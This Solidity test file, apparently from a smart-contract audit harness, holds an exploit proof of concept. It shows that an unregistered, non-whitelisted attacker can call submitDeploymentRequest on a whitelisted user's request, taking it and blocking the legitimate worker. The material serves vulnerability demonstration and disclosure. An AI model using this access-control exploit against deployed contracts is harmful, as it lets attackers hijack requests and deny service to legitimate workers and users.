// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_149_L06_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal constant WORKER = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // legitimate worker registers a public key
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pidA = bytes32(uint256(1));
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqA = _createWhitelisted(address(0xA1), 1, pidA);
        bytes32 reqB = _createWhitelisted(address(0xA2), 2, pidB);

        // Before attack: legitimate worker picks request A successfully
        vm.prank(WORKER);
        bool okBefore = _probe(
            "worker_pickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "before probe failed");

        // Attacker (non-whitelisted, unregistered) picks request B
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After attack: legitimate worker cannot pick fresh request B
        vm.prank(WORKER);
        bool okAfter = _probe(
            "worker_pickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "after probe should revert");
    }

    function _createWhitelisted(address user, uint256 tokenId, bytes32 pid)
        private
        returns (bytes32 reqID)
    {
        nft.mint(user, tokenId);
        blueprint.addWhitelistAddress(user);
        vm.prank(user);
        reqID = blueprint.createAgentWithWhitelistUsers(
            pid, "base64Proposal", address(0), "https://server", tokenId
        );
    }
}
